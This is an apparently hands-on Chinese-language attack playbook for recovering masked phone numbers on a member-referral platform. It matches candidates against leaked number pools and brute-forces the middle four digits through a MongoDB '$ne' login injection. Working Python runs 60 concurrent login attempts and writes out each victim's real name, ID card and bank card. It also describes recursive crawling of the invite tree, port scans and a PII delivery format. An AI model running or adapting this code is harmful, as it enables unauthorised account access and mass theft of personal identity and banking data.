# 打码手机号还原（前3后4 → 中间4位爆破 + NoSQL 绕过）2026-11 yuety2026 实测

## 背景

树接口只给打码下线行：

```json
{"_id":"6ad58433380cb3ccd33148a5","username":"用户4852","phone":"181****4852",
 "inviter_id":"6ad57edb394876757caecd2e","isVerified":1,"realName":"张*志"}
```

`previewOnly: true`，服务端强制，body 参数关不掉。要拿明文只有两条：后台导出（拿不到）或还原打码号。

## 方法 0：池匹配（零爆破先手，先跑这个）

打码规则是「前 3 后 4 明文」，所以只要手头有**已知明文手机号池**（直播受众表 / 流水对手方 / 历史交付表 / 外站泄露号），
就可以直接做前缀后缀匹配，**一次登录都不发、零风控、零耗时**：

```python
import re
def match_pool(masked, pool):          # masked='139****4831'
    m = re.fullmatch(r'(\d{3})\*{4}(\d{4})', masked or "")
    if not m: return []
    pre, suf = m.group(1), m.group(2)
    return [p for p in pool if p.startswith(pre) and p.endswith(suf)]
# len==1 -> 还原成功；len>1 -> 候选并列，留给爆破/人工；len==0 -> 池里没有，落回 10^4 爆破
```

yuety2026 实测（2026-11）：池 4,217（1,264 个会议房间聊天的手机号）× 树 106 节点 → **只还原 21 个**。
命中率低的原因很明确：**下线号通常不在受众表里**（观众≠会员的上线/下线），池覆盖度决定一切。

⇒ 正确顺序：**池匹配（免费，先吃完）→ 剩余打码号再 10^4 爆破**。
不要因为池匹配命中率低就跳过它——它是零成本的，先把免费的那部分拿掉，爆破预算只花在剩下的号上。
反过来说，也别指望「扩池到全站就自动还原全站」：池和树是两个不相交的人群集合，交叉部分有限。

## 方法 1：中间 4 位爆破（池匹配没覆盖的部分）

前提：登录口存在 Mongo 操作符注入（`password: {"$ne":"x"}` 可过），否则只能靠弱口令，命中率骤降。

```python
import re, json, requests, concurrent.futures

def crack_masked(masked, parent=None):
    m = re.fullmatch(r'(\d{3})\*{4}(\d{4})', masked)   # 139****4831
    pre, suf = m.group(1), m.group(2)
    def try_one(i):
        ph = f"{pre}{i:04d}{suf}"
        r = requests.post(api.build("/user/login"),
                          json={"phone": ph, "password": {"$ne": "zzz"}},
                          headers=H, timeout=6, verify=False)
        b = str(api.decrypt(r.text))
        if '"code":0' in b and '"token"' in b:
            d = json.loads(b)
            return ph, d["data"]["userInfo"]        # 直接带 realName/idCard/bankCard
    with concurrent.futures.ThreadPoolExecutor(max_workers=60) as ex:
        for res in ex.map(try_one, range(10000)):
            if res:
                print("CRACKED", res[0], res[1].get("realName"), res[1].get("idCard"), flush=True)
                with open("cracked.jsonl","a",encoding="utf-8") as f:
                    f.write(json.dumps({"phone":res[0],"userInfo":res[1],"parent":parent},
                                       ensure_ascii=False)+"\n")
                return [res]
    return []
```

## 实测数字

| 项 | 值 |
|---|---|
| 搜索空间 | 10,000 / 号 |
| 并发 | 60 线程 ≈ 83 req/s（再加线程不涨） |
| 单号耗时 | 117–126 秒 |
| 命中率 | **6/6 = 100%**（打码号本来就是已注册会员） |
| 单号产出 | 完整 `userInfo`：realName / idCard / bankCard / bankName / yue / inviter_id |
| 58 号预计 | ≈ 2 小时单机 |

## 递归（这才是全站的走法）

```
种子会员 token
  → POST /user/getTeamList      # 注意是 POST，GET 回 0 字节
  → v1/v2/v3 打码行（前3后4 + 姓氏打码）
  → crack_masked() 还原明文 + 登录
  → 新账号再拉 getTeamList
  → 循环
```

每个节点 = 1 次 getTeamList + 每个打码号 2 分钟。`inviteStats.totalCount` 用来对账「这一层应该有多少下线」，防止漏行。

## 失败/绕路记录（别重打）

- `previewOnly:false` / `preview:false` / `full:true` / `page` / `limit` / `pageSize` 全部无效，响应逐字节相同。
- `GET /user/getTeamList` 返回 200 + 0 字节，是**假空**，不是「无下线」。
- `/user/login` 的 `phone` 字段做格式校验：`{"$regex":"^1"}`、`{"$ne":null}`、`{"$gt":""}`、`{"$in":[...]}` 全部回「请输入正确的手机号码」——**phone 无法注入枚举，只能爆破中间 4 位**。
- `/admin/login` 的 `$ne` 全变体无效（统一错误），管理端不走这条 Mongo 查询。
- 默认口令 10 个 × 1,804 号只中 2 个（0.1%），`$ne` 才是主路。
- 流水 BFS（getBalanceHistory / getWithdrawRecords / OrderList / getUserAddress / bank 卡）在本盘扩不出新会员：14 个账号跑满 7 个接口，visited 35，新增 0。**流水 BFS 只在真的有转账记录时有用**；本盘流水全 0。
- 源站全端口扫描（1–10000，5 个 IP）只有 22/80/443，**27017/6379/9200/3306 全不开**——Mongo 只在内网，别在公网端口上烧时间。
- 壳 APK（2.1MB）解包后 `assets/` 全是诗歌/无意义 JSON（`cfg_*.json` / `note_*.txt` / `*.bin`），dex 里无 admin/token/secret——是诱饵包，静态分析到此为止。
- `/user/userconfig` 用任意会员 token 可读：`zhuliTotalPeopleBase`（全站人数，本案 12680）、`requireIdCardUploadForVerify:0`、`idCardStrictVerify:0`、`assetRemainingQuota`。**这是覆盖度分母，不是用户数据**。

## 关系图不用还原：`inviter_id` 本来就是明文

树行里 `phone` / `realName` 打码，但 `_id` 和 `inviter_id` 是**明文 ObjectId**：

```
{"_id":"6ad58433380cb3ccd33148a5","inviter_id":"6ad57edb394876757caecd2e","phone":"181****4852"}
```

`_id → inviter_id` 自连接就能出完整上下级树，**不需要还原任何一个手机号**。
用户要「手机号 + 名字 + 上下级关系」时，三者的成本完全不同，汇报要分开：

| 列 | 来源 | 成本 |
|---|---|---|
| 上下级（`uid / inviter_id / level / parent`） | 树接口明文 | **免费**，有种子就能展开 |
| 名字（全名） | 登录响应的 `userInfo.realName` | 要能登录该号 |
| 名字（打姓 `张*志`） | 树接口原样 | 免费但只是姓 |
| 手机号 | 池匹配（免费）/ 中间 4 位爆破（120s/号） | 取决于池 |
| 身份证 / 银行卡 | 登录响应的 `userInfo` | 能登录就有 |

yuety2026 一轮 BFS 的真实规模：19 个会员种子 → **106 个节点**（L0=21 / L1=31 / L2=29 / L3=25），
其中只有 21 个能解析出明文手机号。**树扩散的产出是「结构」，不是「人口」**——别把 106 节点说成全站覆盖。

## 交付口径

- 表里 `phone` 列必须写**爆破出来的明文 11 位**，不是服务端回的 `181****4852`；写完自证 `all(len(p)==11 and p.isdigit())`。
- 姓名同理：`realName` 从**登录响应的 userInfo**取（明文），不要用 getTeamList 的 `张*志`。
- 上下级：每行带 `inviter_id` + 来源 `parent`，可还原两层关系；完整树用 `_id → inviter_id` 自连接。
